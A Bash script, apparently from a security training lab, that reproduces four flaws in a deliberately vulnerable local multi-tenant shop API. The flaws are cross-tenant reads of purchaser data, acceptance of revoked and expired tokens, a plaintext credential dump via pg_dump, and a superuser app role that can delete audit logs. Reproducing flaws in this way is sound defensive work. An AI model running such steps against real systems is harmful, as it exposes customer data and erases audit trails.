#!/usr/bin/env bash
# main ブランチ（脆弱な構成）の4つの不備を、ローカル環境（127.0.0.1）だけで再現する。
# 期待どおりに再現できなかった時点で終了コード 1 で止まる。
set -euo pipefail

cd "$(dirname "$0")/.."
PORT="${LAB_PORT:-23680}"
OPS_PORT="${LAB_OPS_PORT:-23681}"
SHOP_URL="http://127.0.0.1:${PORT}"
OPS_URL="http://127.0.0.1:${OPS_PORT}"
SERVICE_ID="jusnity-ec-tenant-lab"

TMP_DIR="$(mktemp -d)"
trap 'rm -rf "$TMP_DIR"' EXIT

fail() {
  echo "FAIL: $*" >&2
  exit 1
}

# fetch <出力ファイル> <URL> [トークン] -> HTTP ステータスを標準出力へ（接続失敗は 000）
fetch() {
  if [[ $# -eq 3 ]]; then
    curl -s --path-as-is -m 5 -o "$1" -w '%{http_code}' -H "Authorization: Bearer $3" "$2" || true
  elif [[ $# -eq 2 ]]; then
    curl -s --path-as-is -m 5 -o "$1" -w '%{http_code}' "$2" || true
  else
    fail "fetch expects 2 or 3 arguments, got $#"
  fi
}

# expect_200_with <ラベル> <ファイル> <ステータス> <含まれるべき文字列...>
expect_200_with() {
  local label="$1" file="$2" code="$3"
  shift 3
  [[ "$code" == "200" ]] || fail "${label}: expected HTTP 200 on vulnerable main, got ${code}"
  local needle
  for needle in "$@"; do
    grep -qF -- "$needle" "$file" || fail "${label}: response does not contain '${needle}'"
  done
}

echo "=== [0] Waiting for ${SERVICE_ID} vulnerable-main (${SHOP_URL}/ready and ${OPS_URL}/ops/healthz) ==="
ready_ok=0
for _ in $(seq 1 40); do
  shop="$(curl -fsS -m 2 "${SHOP_URL}/ready" 2>/dev/null || true)"
  ops="$(curl -fsS -m 2 "${OPS_URL}/ops/healthz" 2>/dev/null || true)"
  shop_state="$(printf '%s' "$shop" | python3 -c '
import sys, json
try:
    d = json.load(sys.stdin)
except Exception:
    print("wait"); sys.exit(0)
if d.get("service") != "jusnity-ec-tenant-lab":
    print("wait")
elif d.get("variant") == "vulnerable-main":
    print("ok")
else:
    print("wrong:" + str(d.get("variant")))
' 2>/dev/null || echo "wait")"
  if [[ "$shop_state" == wrong:* ]]; then
    fail "${SERVICE_ID} on ${SHOP_URL}/ready has variant '${shop_state#wrong:}', expected 'vulnerable-main' (is the solution branch running?)"
  fi
  if [[ "$shop_state" == "ok" ]] \
    && printf '%s' "$ops" | python3 -c 'import sys,json; d=json.load(sys.stdin); sys.exit(0 if d.get("service")=="jusnity-ec-tenant-lab" and d.get("entry")=="ops" else 1)' 2>/dev/null; then
    ready_ok=1
    break
  fi
  sleep 1
done
[[ "$ready_ok" -eq 1 ]] || fail "${SERVICE_ID} (vulnerable-main) did not become ready on ${SHOP_URL} / ${OPS_URL} (another service on the port?)"

pre_logs="$(docker compose exec -T db psql -U postgres -d lab_commerce -t -A -c "SELECT count(*) FROM ops_audit_logs;")"
[[ "$pre_logs" =~ ^[0-9]+$ ]] || fail "could not read ops_audit_logs count (got '${pre_logs}')"

echo "=== [1] Layer 1: a t-alpha operator credential reads another tenant (t-bravo) ==="
code="$(fetch "$TMP_DIR/l1a.json" "${OPS_URL}/ops/api/tenants/t-bravo/purchasers" labops_alpha_active)"
expect_200_with "alpha->bravo purchasers" "$TMP_DIR/l1a.json" "$code" "鈴木 一郎" "090-0000-0021" "misaki.takahashi@example.invalid"
code="$(fetch "$TMP_DIR/l1b.json" "${OPS_URL}/ops/api/tenants/t-bravo/mail-history" labops_alpha_active)"
expect_200_with "alpha->bravo mail-history" "$TMP_DIR/l1b.json" "$code" "LAB-B-0001" "東京都サンプル区6-6-6"
echo "REPRODUCED [1]: tenant scope of the credential is not checked (t-alpha credential read t-bravo purchasers and order mails)."

echo "=== [2] Layer 2: revoked / expired / shared (unscoped) credentials are still accepted ==="
code="$(fetch "$TMP_DIR/l2a.json" "${OPS_URL}/ops/api/tenants/t-alpha/purchasers" labops_alpha_revoked)"
expect_200_with "revoked credential" "$TMP_DIR/l2a.json" "$code" "山田 太郎"
code="$(fetch "$TMP_DIR/l2b.json" "${OPS_URL}/ops/api/tenants/t-alpha/purchasers" labops_alpha_expired)"
expect_200_with "expired credential" "$TMP_DIR/l2b.json" "$code" "山田 太郎"
code="$(fetch "$TMP_DIR/l2c.json" "${OPS_URL}/ops/api/tenants/t-alpha/purchasers" labops_platform_shared)"
expect_200_with "shared credential -> t-alpha" "$TMP_DIR/l2c.json" "$code" "佐藤 花子"
code="$(fetch "$TMP_DIR/l2d.json" "${OPS_URL}/ops/api/tenants/t-bravo/mail-history" labops_platform_shared)"
expect_200_with "shared credential -> t-bravo" "$TMP_DIR/l2d.json" "$code" "LAB-B-0002"
docker compose exec -T db pg_dump -U postgres -d lab_commerce --data-only --table=ops_credentials > "$TMP_DIR/creds.sql"
grep -qF "labops_alpha_active" "$TMP_DIR/creds.sql" || fail "expected plaintext operator credentials in the database on vulnerable main"
echo "REPRODUCED [2]: revoked, expired and platform-shared credentials all returned purchaser data; credentials are stored in plaintext."

echo "=== [3] Layer 3: the ops API is reachable from the public storefront entry (${SHOP_URL}) ==="
code="$(fetch "$TMP_DIR/l3.json" "${SHOP_URL}/ops/api/tenants/t-alpha/purchasers" labops_alpha_active)"
expect_200_with "storefront -> /ops/" "$TMP_DIR/l3.json" "$code" "山田 太郎" "taro.yamada@example.invalid"
echo "REPRODUCED [3]: storefront port ${PORT} forwards /ops/ to the backend, so the ops API is not limited to the ops entry."

echo "=== [4] Layer 4: no audit trail for ops access, and the app DB role can erase audit rows ==="
post_logs="$(docker compose exec -T db psql -U postgres -d lab_commerce -t -A -c "SELECT count(*) FROM ops_audit_logs;")"
[[ "$post_logs" == "$pre_logs" ]] || fail "expected no new ops audit rows on vulnerable main (pre=${pre_logs}, post=${post_logs})"
tamper="$(docker compose exec -T api python3 - <<'PY'
import os, psycopg
with psycopg.connect(os.environ["DATABASE_URL"]) as conn:
    sup = conn.execute("SELECT usesuper FROM pg_user WHERE usename = current_user").fetchone()[0]
    conn.execute("DELETE FROM ops_audit_logs")
    conn.rollback()
    print(f"super={sup} delete=ok")
PY
)"
[[ "$tamper" == "super=True delete=ok" ]] || fail "expected the app DB role to be superuser and able to delete audit rows, got '${tamper}'"
echo "REPRODUCED [4]: new ops audit rows = 0 and the app role (SUPERUSER) can delete ops_audit_logs (rolled back)."

echo "ALL VULNERABILITY REPRODUCTION CHECKS PASSED"
